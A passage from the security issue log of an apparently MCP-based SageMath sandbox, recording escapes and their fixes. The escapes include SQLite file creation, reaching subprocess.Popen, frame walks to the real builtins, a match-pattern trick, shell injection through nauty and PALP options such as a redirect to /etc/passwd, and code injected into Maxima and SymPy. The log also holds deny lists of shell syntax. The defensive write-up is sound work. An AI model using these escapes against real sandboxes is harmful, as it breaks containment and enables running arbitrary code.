  common base `_CData` is not exported) join `INTERPRETER_CLASSES` under the
  kind "ctypes". So `a.ctypes` itself is a view and `a.ctypes.shape` is refused.
  A unit test fails if Python adds a seventh base.

Both act at runtime, so corpus verdicts do not move.

### How to verify

In `tests/test_boundary.py`, `test_a_module_caller_code_is_not_offered_becomes_a_view`,
`test_a_module_is_judged_by_the_name_it_was_made_with`,
`test_the_ctypes_interface_of_an_array_is_held`, `test_a_ctypes_object_is_held`
and `test_every_kind_of_ctypes_object_is_held` (fail on `main`), with
`test_the_modules_caller_code_is_offered_stay_usable` as their counterweight. On
real Sage, `test_numpys_ctypes_interface_is_held` (three spellings, none calling
into ctypes) and `test_what_sages_databases_and_catalogs_offer_still_works`
(`codes.HammingCode`, `groups.permutation.Symmetric`, `math`, `operator`, numpy).

### Status

Fixed 2026-12-15.

## 118. Sage's SQL databases created files wherever caller code chose — critical — DONE

### What was wrong

Three doors, one layer under them:

- `SQLDatabase` is offered. `SQLDatabase(path, read_only=False)` passes any
  path ending in `.db` to `sqlite3.connect`, which creates the file. SQLite
  opens files in C, so stripping `open` from caller builtins does nothing here,
  and item 114's sweep for `open(<parameter>, "w")` could not see it.
- `GenericGraphQuery(sql)` and `SQLQuery(database, sql)` run the SQL they are
  given. Their database is Sage's own graph database, whose connection is
  writable whatever `read_only` says: in `sage.databases.sql_db`, `read_only` is
  a flag the table-editing methods check, and the connection itself opens
  read-write. So `GenericGraphQuery("ATTACH DATABASE '<path>' AS a")
  .query_results()` created a file at any path, and `VACUUM INTO '<path>'`
  writes a copy of the database to one.
- `get_cursor()` and `get_connection()` on any of these databases hand out the
  raw sqlite3 objects. A cursor runs any SQL. A connection can also lift its
  own limits, including `enable_load_extension` (read from the sqlite3 API, not
  tried).

Removing the names `SQLDatabase` and `SQLQuery`, the fix the review proposed,
would have left the second and third doors open: `GenericGraphQuery`,
`GraphQuery`, `GraphDatabase` and `CremonaDatabase` are offered too.

Reported 2026-12-15 by the fifth automated review of #362 (the constructor and
the raw cursor), and kept out of it as pre-existing; the query-object door was
found while verifying. Verified on real SageMath 10.10 through the worker, into
a temporary directory: `SQLDatabase(path, read_only=False)` created `caller.db`,
`repr(D.get_cursor())` and `repr(GraphDatabase().get_connection())` were raw
sqlite3 objects, and `GenericGraphQuery("ATTACH DATABASE '<path>' AS a")
.query_results()` created `attached.db`. Present since those names were
allowlisted.

### Why critical

It creates and writes files at any path the worker's user can write, with
tables and rows of the caller's choosing: item 114's class. A raw connection
adds native-extension loading.

### The fix

- At startup the worker (`_secure_sql_databases`) gives
  `sage.databases.sql_db` a `sqlite3` whose `connect` opens every database
  read-only (`mode=ro`), with ATTACH limited to none. SQLite then refuses every
  write, creates no file that is not there, and refuses `ATTACH` and
  `VACUUM INTO` (which attaches its target), whoever runs the SQL. Checked first
  on plain SQLite against temporary files.
- `SQLDatabase.__init__` refuses unless the instance's class is one Sage
  defines (`GraphDatabase`, `MiniCremonaDatabase`, `LargeCremonaDatabase`),
  each of which opens a database it locates itself, compared by identity with
  the class its module defines. A caller's subclass is refused too, and so is a
  class that only claims to be Sage's: three-argument `type()` sets a class's
  module and name from a dict (third review of #363). An integration test fails when a Sage release adds another
  subclass. A reset rebuilds the namespace in the same worker and runs this
  again, so the guard is installed once and recognised after that; wrapping it
  once more per reset would have stacked until a query hit the recursion limit
  (review of #363). The worker imports `sqlite3` only once Sage's SQL layer
  has, so a Python built without that optional module still starts a worker
  (same review).
- The boundary holds `sqlite3.Connection` and `sqlite3.Cursor` under the kind
  "SQLite connection", so caller code can neither lift those limits nor run
  SQL on a raw cursor.

Sage's databases still answer: `GraphQuery(...).query_results()` and
`CremonaDatabase().elliptic_curve('11a1')` read as before. A database of the
caller's own (`SQLDatabase()`, in a temporary file) is no longer offered: it is
storage rather than mathematics, and it reached the same SQL. All of this acts
at runtime, so corpus verdicts do not move.

### How to verify

`tests/test_sage_worker.py::test_the_worker_opens_sages_sql_databases_read_only`
and `tests/test_boundary.py::test_a_raw_sqlite_connection_or_cursor_is_held`
(fail on `main`). On real Sage, `test_sages_sql_databases_write_nothing` (six
doors; the directory stays empty), `test_every_sage_sql_database_is_one_the_worker_lets_open`, `test_the_sql_guard_survives_resets_without_stacking`,
and the database counterweights in
`test_what_sages_databases_and_catalogs_offer_still_works`.

### Status

Fixed 2026-12-15.

## 119. Offered modules handed out what they had imported — critical — DONE

### What was wrong

A module's namespace holds the names it imported as well as the ones it
defines, and an attribute read on an offered module reached all of them. On
SageMath 10.10:

- `lattice_polytope.Popen` was `subprocess.Popen`, and
  `lattice_polytope.tmp_filename` Sage's temporary-file helper;
- `graph_coloring.LazyImport` was Sage's lazy importer, which binds any
  attribute of any module to a name, and `designs.lazy_import` (and the same
  name on five more modules) its function;
- `lattice_polytope.sage` was the root `sage` package, because the module does
  `import sage....`, and from it every module: `sage.all`,
  `sage.misc.lazy_import`, `sage.interfaces`, `sage.repl`;
- `type()` of any of the 433 offered names that are lazy-import proxies
  (`codes`, `groups`, `lattice_polytope`, ...) was the lazy importer's class.

The validator accepts each spelling: it refuses the names it knows (`persist`,
`os`), and none of these is one. At runtime nothing judged them: item 112 holds
interpreter objects by class and item 117 module objects by name, and these are
classes and functions. Most offered modules are lazy-import proxies, which
forward attribute reads to the module, so a check on module objects alone would
have missed them as well.

Raised 2026-12-15 by the second automated review of #363 (the root package, as
pre-existing); the imported helpers and the proxies' class were found while
verifying it. Verified on real SageMath 10.10 through the worker, harmlessly,
by the repr of each value: `<class 'subprocess.Popen'>`,
`<class 'sage.misc.lazy_import.LazyImport'>`, `<cyfunction lazy_import ...>`,
`<module 'sage' ...>`, `<module 'sage.misc.lazy_import' ...>`. None was
called. Present since those modules were offered.

### Why critical

`Popen` runs any program, and the lazy importer reaches any function of any
module: arbitrary code in the worker.

### The fix

- A value read off one of Sage's modules, directly or through a lazy-import
  proxy, is judged by where it comes from. It is refused if that is a module
  the namespace scrub treats as dangerous (`scrub_catalog.DANGEROUS_SAGE_MODULES`:
  the lazy importer, temporary files, pickling and the rest), or a module
  outside Sage other than a few vetted ones (`math`, `operator`, `copy`,
  `functools`, `collections`, `warnings`, `ppl`; builtin classes and data, not
  builtin functions). Across the 38 offered Sage modules on 10.10, 619 values
  come from Sage and 20 from outside it. The rule refuses `Popen`, the
  lazy-import helpers and `tmp_filename`, and also `StringIO`, `IOBase` and a
  `copyreg` helper, which nothing needs.
- A lazy-import proxy is judged by what it stands for, wherever it turns up:
  a proxy for an interpreter object or a withheld module is held like the
  object itself, and a proxy for anything else is handed out unchanged.
- The lazy importer's class is withheld as a value, so `type(codes)` is a view.
- The module rule holds the root `sage` package, `sage.all` and the dangerous
  modules, so `lattice_polytope.sage` is a view.
- The same checks apply where a name is read some other way. `attrcall` reads
  its name through the boundary, so `attrcall('Popen', ...)(lattice_polytope)`
  is refused as the dotted read is. Augmented assignment (`t.name += x`,
  `t[k] += x`) loaded its target with no guard and handed it to the other
  operand's `__radd__`; it now loads it through the same checks and refuses a
  value a read would hold. `sage.interfaces` joins the dangerous origins, as the
  namespace scrub treats it. All three from the third review of #363. The
  fourth review caught two regressions in the augmented-assignment rewrite
  before merge, both fixed: a function read as the target's object stays the
  function (`C.f.calls += 1`), and a snippet that ends with one still reports a
  statement. The fifth review caught the fix for the second one nesting a list
  in a class body, the one statement list the boundary walks itself, so
  `class S:` / `c['n'] += 1` failed to compile; the class body is now
  flattened as every other body is (`test_augmented_assignment_in_a_class_body_compiles`).

The server's generated code reads attributes only off modules it imports from
outside Sage (`json`, `base64`, `io`), which this does not judge, and calls
`hasattr` on `sage.all`. All of it acts at runtime, so corpus verdicts do not
move.

### How to verify

In `tests/test_boundary.py`, `test_an_offered_module_withholds_what_it_imported`,
`test_the_root_package_sage_all_and_dangerous_modules_are_held`,
`test_the_lazy_importer_class_is_withheld` and
`test_a_proxy_is_judged_by_what_it_stands_for` (fail on `main`), with
`test_an_offered_module_hands_out_its_mathematics` and the proxy edge cases as
counterweights. On real Sage, `test_offered_modules_hand_out_only_their_mathematics`
(six spellings, none called) and the catalog counterweights in
`test_what_sages_databases_and_catalogs_offer_still_works`
(`lattice_polytope.LatticePolytope`, `designs.steiner_triple_system`,
`graph_coloring.vertex_coloring`, `propcalc.formula`).

### Status

Fixed 2026-12-15.

## 120. Frames and module namespaces reached the interpreter's real builtins — critical — DONE

### What was wrong

Caller code may define generators, and a generator's `gi_frame` is its frame.
Inside a running generator, `me.gi_frame.f_back` is the frame of the caller
code that resumed it, and that frame's `f_back` is the worker's own, whose
`f_builtins` is the interpreter's real builtins dict: `open`, `__import__`,
`eval`, everything the restricted builtins leave out. A Cython function's
`func_globals` (every offered Cython function has one) is its module's
namespace, `__builtins__` included. The validator knows none of `gi_frame`,
`f_back`, `f_builtins`, `f_globals`, `tb_frame` or `func_globals`, and at runtime
frames and dicts were ordinary values.

Raised 2026-12-15 by the third automated review of #363, as pre-existing.
Verified on real SageMath 10.10 through the worker, harmlessly: inside a running
generator, `'open' in b` and `'__import__' in b` were both true for
`b = me.gi_frame.f_back.f_back.f_builtins`. Nothing in it was called. On `main`
the `func_globals` dicts of all 73 offered Cython functions reached caller code;
item 117's module rule happens to refuse each one, because each holds a module,
and this item no longer relies on that. Present since caller code could define
generators.

### Why critical

The real builtins are arbitrary code in the worker.

### The fix

- Frames, code objects and tracebacks are held by type (`types.FrameType`,
  `CodeType` and `TracebackType`, none of which can be subclassed) under the
  kind "interpreter internals". So `g.gi_frame`, `g.gi_code`, `cr_frame` and
  `tb_frame` are views, and `f_back`, `f_builtins` and `f_globals` are refused
  on them.
- A dict that carries `__builtins__` is a module's or a function's namespace,
  and is held under the kind "namespace", alone or inside a container.

A generator's values are untouched: `next(g)`, `list(g)` and `for` loops work
as before. Runtime only, so corpus verdicts do not move.

### How to verify

`tests/test_boundary.py::test_frames_code_and_tracebacks_are_held` and
`test_a_namespace_dict_is_held` (fail on `main`). On real Sage, three spellings
in `test_offered_modules_hand_out_only_their_mathematics`, and the generator
counterweight in `test_what_sages_databases_and_catalogs_offer_still_works`.

### Status

Fixed 2026-12-15.

## 121. Methods of offered objects passed caller text to a shell — critical — DONE

### What was wrong

Sage runs external programs for some of its mathematics, and several of the
functions that do so build a `/bin/sh -c` command by pasting in a string
argument:

- `graphs.nauty_geng(options)`, `nauty_genbg`, `nauty_genktreeg`,
  `digraphs.nauty_directg(..., options)`, `hypergraphs.nauty(..., options)`
  and `graphs.planar_graphs` (plantri): the program path is quoted and the
  options are not.
- `LatticePolytope.poly_x(keys)` and `nef_x(keys)`, through
  `sage.geometry.lattice_polytope._palp(command, ...)`, which resolves the
  PALP program safely and pastes the rest of `command` into
  `"%s <%s >%s"`, run with `shell=True`.
- `lcalc(args)` and `sympow(args)`, "the complete command-line interface",
  which run `os.popen('lcalc %s' % args)`.
- `latex.check_file(name)` (`kpsewhich %s`, already refused by name) and
  `SQLDatabase.save(filename)` (`os.system('cp ...')`, refused by the `save`
  prefix).

All of `graphs`, `digraphs`, `hypergraphs`, `lattice_polytope`, `lcalc` and
`sympow` are offered, and none of the method names is one the validator
knows. Item 119's origin check passes these functions, because they are
defined in ordinary Sage modules. Raised by the third automated review of #363
for PALP; a sweep of Sage's source (`shell=True`, `os.system`, `os.popen`)
found the rest.

Verified by reading the source, and by logging (an audit hook that blocked
nothing) the commands Sage's documented examples issue on SageMath 10.10: the
caller's options appear word for word in the `/bin/sh -c` string, for
instance `.../bin/geng 3` for `nauty_geng("3")`.

### Why critical

Text in a shell command is a command.

### The fix

The worker judges every process start where Python announces it
(`spawns.py`): an audit hook on `subprocess.Popen`, `os.system`,
`os.posix_spawn`, `os.exec*` and `os.spawn*`, installed once, after the
namespace is built, and never removable. It does not matter which Sage
function asked, or whether its module imported `Popen` before the worker
started. Every start needs a program from Sage's mathematics (`_PROGRAMS`, read
off Sage's feature catalogue and a sweep of its source: nauty's generators,
PALP, plantri, lcalc, sympow, gfan, cdd, lrs, LattE, 4ti2, msolve, and the
interpreters Sage's own methods drive, such as Singular and GAP) that is not a
file in the temporary directories. The TeX toolchain, ImageMagick, ffmpeg,
Graphviz, java, compilers, SAT solvers and Sage's own scripts are not in it. A
shell command, where caller text arrives, must also be plain:

- no `;`, `|`, `&`, `$`, backquote, glob or newline, brackets only in quotes,
  and one `-c` command;
- `<`/`>` only into the temporary directories;
- each argument an option or number, a bracketed list (sympow's curve), or a
  path inside the temporary directories.

An argument list (`Popen([...])`, `posix_spawn`, and the `exec` with which
pexpect starts Singular) is one Sage builds from fixed options, its own
temporary files and its installation (gap's `--systemfile`), and only its
program is judged. `os.spawn*` is refused; Sage never uses it. A first version
judged argument lists like shell words and refused libgap's start-up, cdd and
Singular; the full integration suite found all three. The first automated
review of #364 found `gentourng` (`digraphs.tournaments_nauty`) missing; nauty
is now listed as Sage's feature declares it, under a distribution's
`nauty-` prefix too.

A reset rebuilt the namespace by running the startup code again, which now
ran in the private directory and under the gate: an operator's startup that
reads a relative path or starts a program broke every later call (first
review of #364). A reset in a hardened worker now runs it again in the
directory it first ran in, still under the gate, so it binds fresh objects.
If it cannot run there now, what it bound the first time is reused, so the
session keeps working (second review).

The shell screen first read the whole command, quotes included, so an install
path that `shlex.quote` had quoted (a space, `(`, `~`, an accented letter), or
one with `@` or `%`, which it leaves alone and sh takes literally, made every
nauty call fail (second review). It now follows sh's quoting. Inside single
quotes nothing is interpreted. Inside double quotes `$`, backquotes and
backslashes are refused. Outside quotes `@` and `%` are literal.

That change also let an argument that looked like a path hold any character.
A relative path resolves inside the working directory, which is one of the
temporary directories, so any quoted text with a slash in it passed as a
temporary path, including a call such as `f("x")/2` that an interpreter would
run (review of the second round before 0.14.1). No caller-reachable shell
command in Sage 10.10, Sage 11.0.rc1 or passagemath 10.8.16 lets the caller
choose an interpreter as its program, because `_palp` looks its program up as
a PALP executable, so this widened the rule without opening a route. An
argument path is again plain characters (`_PATH`). A quoted install path is
still admitted as the program, and a quoted temporary file as the target of
`<` or `>`, which are the only places Sage's own commands put them.

The same review found two older gaps in the first round's grammar. shlex drops
quotes, so a quoted `'<'` reached the gate as a redirection while sh passes it
on as a word, and the word after it was checked only for resolving inside the
working directory: `geng 4 '<' --out=/etc/passwd` was admitted. A `<` or `>`
inside quotes is now refused, so every redirection the gate sees is one sh
makes, and a target that is empty or another operator is refused too. The
program was judged by its last path component, so `X=/opt/sage/local/bin/geng
rm ..`, where sh reads the first word as an assignment and runs `rm`, was
refused only because the working directory is a temporary one. No Sage
command puts caller text first. A program is now named by its name alone or
by an absolute path.

The temporary directories are Sage's own (`tmp_filename()`, where PALP's files
go) and the worker's private working directory. The worker now runs in the
private one, not wherever the server was started, so a file name with no `/`
lands there. A refusal raises `RefusedProgram`, both a `PermissionError` and a
`CalledProcessError`. Sage's own probes (`sage -p` and the package-system
hints the first sympow call runs, `kpsewhich`) catch one of the two and carry
on, as when a program fails. It carries empty output, as a program that printed
nothing would: on passagemath, libgap's start-up names its workspace file from
`subprocess.getoutput('. "<sysinfo>" && echo ...')`, a shell command the gate
refuses, and reads the output of the failure. `desolve_mintides` and `desolve_tides_mpfr`
compile C code with `gcc` and run it, and are refused.

The gate does not judge a program's own options, or what an admitted
interpreter is later sent (item 112 holds interface objects). It does not see
a process a C library starts without Python, which is why PARI keeps its
`secure` default. Runtime only, so corpus verdicts do not move.

### How to verify

`tests/test_spawns.py` judges the commands Sage 10.10 issued (admitted) and
shell syntax, other programs and outside paths (refused) without starting
anything, and installs the hook in a child interpreter, where only absent
programs are tried. On real Sage,
`test_the_worker_starts_only_sages_mathematics_programs` and the counterweight
`test_sages_external_programs_still_work` (nauty, res/mod, directg, posets,
hypergraphs, PALP, lcalc, and on monolithic Sage sympow and gfan) pass on
SageMath 10.10 and passagemath 10.8.16.

### Status

Fixed 2026-12-16.

## 122. An exit ended the worker and the session — low — DONE

### What was wrong

`SystemExit` is a `BaseException`, and the worker's execute path caught
`Exception` (and `KeyboardInterrupt`, for interrupts). `raise SystemExit` in
caller code (`SystemExit` is offered, like every builtin exception), or a
library calling `sys.exit`, ended the worker, and with it every variable in
the session. On passagemath, `Graph.tikz()` defaults to dot2tex, which calls
`sys.exit(1)` where Graphviz is missing. Found while fixing item 114.

### Why low

Only the caller's own session is lost; `cancel_sage_session` does the same.

### The fix

An exit is an error in that call (type `SystemExit`), and the session goes on.
Reporting an error runs caller code (an exception's `__str__`, an exit's
value), so a failure there, an exit included, gives a fixed message instead
(first review of #364).

So is everything else of the family that is not an `Exception`, such as
`raise GeneratorExit`, `raise BaseException()` or a `BaseExceptionGroup`, and
the main loop catches whatever still gets past the execute path, such as an
interrupt while a snippet is validated. That costs one call, not the session
(second review).

That last resort must not keep a session after a trusted call (review of the
second round before 0.14.1). A tool's prelude runs `from sage.all import *`,
which puts back every name the scrub removed, and the reseal in `_execute`'s
`finally` takes them away again. An interrupt landing inside the reseal used
to end the worker. With the last resort it would have kept a session whose
namespace still held those names, with a caller's dead-code reservations of
them still honoured. The reseal now starts again until it completes, and
whatever still gets past `_execute` on a trusted call ends the worker as
before. A reset whose startup code is interrupted or exits reuses what it
bound the first time, and the directory the startup first ran in is read
before it runs, not after.
With item 121, dot2tex's start of Graphviz's `dot` is refused where it is
installed, and its `sys.exit(1)` is this error where it is not.

### How to verify

`tests/test_sage_worker.py::test_an_exit_is_an_error_and_the_session_survives`;
on real Sage, the exit in `test_the_worker_starts_only_sages_mathematics_programs`
and `test_a_default_tikz_keeps_the_session`, which on passagemath goes through
dot2tex.

### Status

Fixed 2026-12-16.

## 123. A positional class pattern read any attribute its class named — critical — DONE

### What was wrong

In `case C(p):`, Python binds `p` to `getattr(subject, C.__match_args__[0])`.
Caller code cannot write a dunder, but `type()` takes one as a string key:
`type('C', (), {'__match_args__': ('Popen',)})`, with an `__instancecheck__`
from a metaclass made the same way so that any subject matches, read `Popen`
off `lattice_polytope`. Item 113 refused keyword sub-patterns
(`case C(name=v)`) and assumed `__match_args__` was out of reach. The boundary
holds only a `match` statement's subject; what a pattern captures passes no
guard. Raised by the fourth automated review of #363.

### Why critical

It read past every rule items 117 to 120 added, `subprocess.Popen` included.

### The fix

A positional sub-pattern is refused unless the class is one of the built-in
types that match the subject itself (`int`, `str`, `tuple`, `bool`, `bytes`,
`bytearray`, `dict`, `float`, `frozenset`, `list`, `set`) and the caller has
not rebound that name, in this snippet or earlier in the session, whatever the
name-allowlist setting (first review of #364). Those read no attribute. No Sage class defines
`__match_args__`, so no other class pattern ever took a positional
sub-pattern without failing. `case C():`, sequence, mapping and value patterns
are unchanged.

### How to verify

`tests/test_security_bypass.py::test_a_positional_class_pattern_reads_nothing_unless_its_class_matches_itself`
and the self-matching types in `test_class_patterns_that_read_no_attribute_still_match`.
On real Sage, the `type()` spelling in
`test_offered_modules_hand_out_only_their_mathematics`, and `case str(s)` in
`test_what_sages_databases_and_catalogs_offer_still_works`.

### Status

Fixed 2026-12-16.

## 124. `sage_wraps` copied a module's namespace onto a caller object — critical — DONE

### What was wrong

`sage_wraps` is offered, for writing decorators. It calls
`functools.update_wrapper`, which reads each name in `assigned` off the wrapped
object and merges each dict in `updated` into the wrapper.
`sage_wraps(lattice_polytope)(c)` copied the module's whole namespace onto an
object the caller owns (`updated` defaults to `('__dict__',)`), and
`assigned=('Popen',)` named one attribute. A read off the caller's object is
not a read off a module, so item 119's check never ran. `functools.wraps` and
`update_wrapper` do the same, and functools is an origin item 119 vets. Raised
by the fourth automated review of #363.

### Why critical

It handed out what item 119 withholds, `subprocess.Popen` included.

### The fix

- Every copy by name goes through `functools.update_wrapper`: `functools.wraps`
  calls it, Sage's `sage_wraps` calls it, and so do the decorators Sage builds
  on `sage_wraps` (`specialize`, `options`, `rename_keyword`,
  `decorator_keywords`). The worker replaces it, as functools' attribute and
  in every loaded module that bound it by value (`sage.misc.decorators`
  among them), with a guarded version. That version refuses a module, or a
  lazy-import proxy standing for one, on either side, and merges no dict but
  `__dict__`. It is installed with the process gate, once, in the worker
  process only.
- The namespace's `sage_wraps` is a guarded version too. It refuses a module
  and any `assigned` or `updated` other than the defaults, and it returns a
  decorator that takes the wrapper and nothing else. Decorating a function
  works as before.
- `sage_wraps`, `functools.update_wrapper` and `functools.wraps` are refused
  when read off a Sage module. On SageMath 10.10 only `sage.all` and
  `sage.all_cmdline` hold one of them, behind the root package.

A first version guarded only the namespace's `sage_wraps`. The first automated
review of #364 found four ways around it, all closed by guarding
`update_wrapper` itself:
- a tool fragment's `sage_eval` scope, which is `vars(sage.all)`;
- `from sage.structure.element import *`, which binds Sage's own `sage_wraps`;
- Sage's decorators built on it;
- the decorator `sage_wraps` returns, which takes `updated` again:
  `updated=('__globals__',)` merged a Sage module's globals, real
  `__builtins__` included, into the session namespace.

Runtime only, so corpus verdicts do not move.

### How to verify

`tests/test_sage_worker.py::test_sage_wraps_copies_only_a_routines_metadata`,
`test_update_wrapper_copies_nothing_from_or_onto_a_module` and
`tests/test_boundary.py::test_attribute_copiers_are_withheld_off_modules`. On
real Sage, `test_offered_modules_hand_out_only_their_mathematics` checks five
spellings: the two above, the star export with a module and with `__globals__`,
and `specialize` with a module. A decorator built with `sage_wraps`, and
`specialize(5)(binomial)`, still work in
`test_what_sages_databases_and_catalogs_offer_still_works`.

### Status

Fixed 2026-12-16.

## 125. Names and wrapped objects were written into Maxima, GAP and SymPy source — critical — DONE

### What was wrong

Sage converts a symbolic expression for another interpreter by writing that
interpreter's source, and it took the text of names and wrapped objects as it
found them:

- **Names.** For Maxima, which Sage runs inside the worker through ECL, a
  symbol becomes `_SAGE_VAR_name` and a formal function `'name`, and the text
  goes through `MaximaLib._eval_line`, which splits it on `$` and `;` and reads
  each piece as a statement. GAP gets an expression's repr inside double
  quotes, unescaped. `var('...')` requires an identifier, but `function('...')`
  checks nothing beyond splitting on commas and spaces, and `SR.symbol('...')`
  nothing at all. On SageMath 10.10, `function('a;b')._maxima_init_()` is
  `"'a;b"`: the `;` ends Sage's statement and starts the caller's.
- **Wrapped objects.** `SR._force_pyobject(obj)` (offered, since only dunder
  attributes were refused) wraps any Python object in an expression, and Sage
  wraps some itself: an entry of `hypergeometric([...], [...], z)` or `cases`
  that is not a number stays a wrapped Python object. Maxima's converter
  writes the object's repr into its source (`hypergeometric(['a'],[],x)`
  becomes `"hypergeometric(['a'],[],_SAGE_VAR_x)"`); its direct converter
  hands a wrapped string to `EclObject`, which is ECL's reader; and SymPy's
  converter passes a wrapped object through unchanged, so a string reaches
  `sympify`, which SymPy documents as `eval`. The conversion runs before item
  112's boundary sees a SymPy result.
- **SymPy names.** For a formal function, SymPy's converter calls
  `getattr(sympy, name)` -- the function's name, or its `conversions['sympy']`
  -- with the operands. On SageMath 10.10, `function('expand')((x+1)^2)._sympy_()`
  was SymPy's `expand` applied, `x**2 + 2*x + 1`: the caller's name chose a
  SymPy function to run.

Found 2026-12-17 checking whether caller text could become the code of an
interpreter linked into the worker, whose own process starts item 121's gate
cannot see. Verified by reading Sage's source and by the three text-only
checks above on real Sage; nothing was sent to Maxima or GAP. Present in
every release to date.

### Why critical

Maxima and GAP run in the worker and can write files and start programs below
Python, and `sympify` is Python's `eval`.

### The fix

The worker installs guards in Sage's conversions once, whoever converts
(`src/sagemath_mcp/conversions.py`):

- `function_factory`, which `function()` calls for each name, takes a name
  only if it is an identifier caller code could call as a method (the
  validator's `attrcall` screen: no dunder, nothing it refuses), because
  `Function.__call__` calls `getattr(arg, name)()` on an argument it cannot
  convert, and a `conversions` mapping only of identifiers;
- the Maxima/GAP converter (`InterfaceInit`) writes a symbol only if the text
  it writes (`_SAGE_VAR_` and the name, for Maxima) is an identifier. It is
  judged on that text because the converter names a symbol by `repr(SR(ex))`:
  a callable expression's own repr is `x |--> ...`, and a first version that
  judged that repr refused `h(x) = sin(x)^2 + cos(x)^2` on passagemath, whose
  CI lane found it. SymPy's `symbols()` evaluates nothing, and caller code
  names its symbols with identifiers already;
- the text the Maxima/GAP converter writes for a wrapped value must read as a
  number or a constant: numerals, identifiers, arithmetic, brackets, commas
  only inside brackets (Maxima reads a top-level comma as `ev` flags), and a
  call only to `sqrt`, `exp`, `log` or `matrix`. Every text Sage 10.10 writes
  for its numbers and constants passes (`1.0 - 2.0*%i`, `(2)^(1/2)`,
  `(1+sqrt(5))/2`, `%pi`, `catalan`, `inf`, a field generator);
- `maxima_lib.pyobject_to_max`, which ends in ECL's reader, takes only Python's
  and Sage's integers and rationals and Gaussian rationals, by exact class.
  Anything else is a `TypeError`, on which its one caller falls back to the
  guarded converter's text, as it already did for `pi`;
- SymPy's converter hands SymPy a wrapped value only as a SymPy object or a
  Python number;
- SymPy's converter turns a formal function into the SymPy function class of
  its SymPy name (its `conversions['sympy']`, or its name) if there is one
  (`sin`), and otherwise into `sympy.Function(name)`: never a SymPy helper
  (`expand`, `preview`) and never anything but a function class.

A first version judged a wrapped object by its class (numbers, Sage elements,
constants). An independent review before merge -- the automated review could
not run -- showed the class is not the text: `ElementWrapper(P, s)`, which is
offered, prints `s`, and a constant's Maxima name lives in a dict caller code
can reach (`pi.pyobject()._conversions`). On the first version
`hypergeometric([ElementWrapper(QQ, 'a;b')], [], x)._maxima_init_()` was
`"hypergeometric(['a;b'],[],_SAGE_VAR_x)"`. The text is now what is judged.
The same review found that a formal function's name doubled as a method name:
`function('__reduce__')` was accepted.

`function_factory` is loaded with Sage; the converters and `maxima_lib` are
imported lazily, and are guarded as they are imported (an import hook that
finds nothing itself), because importing `maxima_lib` up front starts Maxima,
0.67 s on every worker start. The boundary refuses `SR.symbol` a name that is
not an identifier, however `symbol` is reached, and refuses
`SR._force_pyobject` outright. Runtime only, so corpus verdicts do not move.

### How to verify

`tests/test_conversions.py` tests each guard with stand-ins for Sage's classes,
and `tests/test_boundary.py` the two `SymbolicRing` rules. On real Sage,
`test_names_and_wrapped_objects_sage_writes_as_source_are_plain` failed before
the fix (Sage accepted `function('a;b')`) and passes after it, and the
counterweight `test_formal_functions_symbols_and_numbers_still_convert`
(formal functions in calculus, `desolve`, Maxima conversions, `SR.symbol`,
SymPy integration, hypergeometric simplification, float and `QQbar`
coefficients, `catalan`, a formal `sin` that SymPy reads as its own) passes. A
wrapped string sent to `integrate` is refused through Maxima's direct
converter too, in a `maxima_lib` guarded as it was imported. The review's
cases (an `ElementWrapper`'s text, `function('__reduce__')`) ran on the first
version and are refused now.

### Status

Fixed 2026-12-17.

## 126. Sage evaluated caller strings as Python with the worker's builtins — critical — DONE

### What was wrong

Caller code is validated before it runs, but Sage evaluates strings as Python
itself, and some of those strings are the caller's. Building a multivariate
polynomial from a string, `PolynomialRing(QQ, 'a,b')('a*b')`, runs
`eval(element, gens, {})` in compiled Cython (`sage_eval` when the string has a
`/`); so do string elements of number fields, fraction fields, free and shuffle
algebras, quotient and infinite polynomial rings, givaro and NTL finite fields
and Boolean polynomial rings. `timeit`, `CartanType`, `OrderedTree`,
`PermutationGroup` given cycle strings, `plot3d`'s coordinate transformations
and `desolve_laplace` evaluate text built from their arguments. Text evaluated
there never met the validator or the boundary. An empty globals dictionary
gets the calling frame's builtins -- the worker's restricted ones, which keep
`__import__` because Sage's compiled code needs it (item 18).

Found 2026-12-17 in the same sweep as item 125, which read every `eval`,
`exec`, `compile` and `sage_eval` in Sage 10.10's library. Verified on real
Sage with an inert string: before the fix `R('a.degree()')` ran the caller's
attribute call inside Sage's `eval` and returned.

### Why critical

Python with the real `__import__` is everything.

### The fix

The worker judges every evaluation where Python announces it
(`src/sagemath_mcp/evals.py`): an audit hook on `exec`, which `eval` and
`exec` raise with the code object they are about to run, installed after the
namespace is built with item 121's, and never removable. Code compiled from a
file runs as it is (an import, which Sage makes lazily during a call), and so
does the worker's own (`<sagecell>`, the guarded `<sage_eval>`, and the
startup code, now compiled as `<sagemcp-startup>`). Anything else is text a
library compiled at runtime, and it may hold only mathematics: no attribute
read or write, import or class statement, no dunder name, and none of the
names the worker withholds (the builtins that open, evaluate or introspect,
and the scrub catalogue's Sage names). Numbers, names, arithmetic, calls,
literals and lambdas pass, so `R('a^2*b + 3*a - 1')` and `R('a^2/3 + b')` still
parse. A class pattern is refused too: `case C(attr=v)` reads an attribute
whose name is a constant, not a name in the code, so neither the attribute
rule nor the dunder rule saw it. The review before merge found it through
`timeit`, which is offered and evaluates its statement with exec;
`timeit('match 1:\n    case int(numerator=n): pass')` ran on the first
version. The withheld names include the validator's forbidden calls
(`attrgetter` and the rest), also from that review.

Three kinds of runtime text are left alone, all found by the full integration
suite: what a module evaluates while it is imported, however deep in its
import (gmpy2's initialisation; scipy's array-API layer, which runs
`exec("from numpy import *")` from a helper), unless caller code is nearer on
the stack, because Python can run a caller's `__del__` in the middle of an
import; what `namedtuple` and `dataclasses` build from identifiers they have
checked themselves, matched by the function that evaluates and not only its
file (the review: `Counter` or `ChainMap` live there too); and a library
function's own template where it reads an attribute or imports a module,
which may do that and nothing more: `desolve_laplace` evaluates
`soln.substitute(...)`, `plot3d`'s transformation of a callable
`lambda u,v: t.subs(...)` (a regression the review found), and SymPy's `parse_expr`
fills its namespace with `exec('from sympy import *', ...)` (SymPy's own
`S('3/2')`, in its Meijer-G tables) while the text it parses is evaluated from
another function, which gets no allowance.

A refusal is `RefusedEvaluation`, a `SecurityViolation`. Runtime only, so
corpus verdicts do not move.

### How to verify

`tests/test_evals.py` judges compiled text without running it (mathematics
passes; attributes, imports, classes, dunder and withheld names do not), the
exemptions with stand-in frames, and installs the hook in a child interpreter.
On real Sage, `test_sage_evaluates_only_mathematics_from_a_string` failed
before the fix and passes after it, and the counterweight
`test_strings_sage_reads_as_mathematics_still_work` (polynomials over QQ and
GF(7), a univariate ring, `desolve_laplace`, SymPy integration and summation,
`@parallel`) passes, with the full integration suite and an unchanged corpus
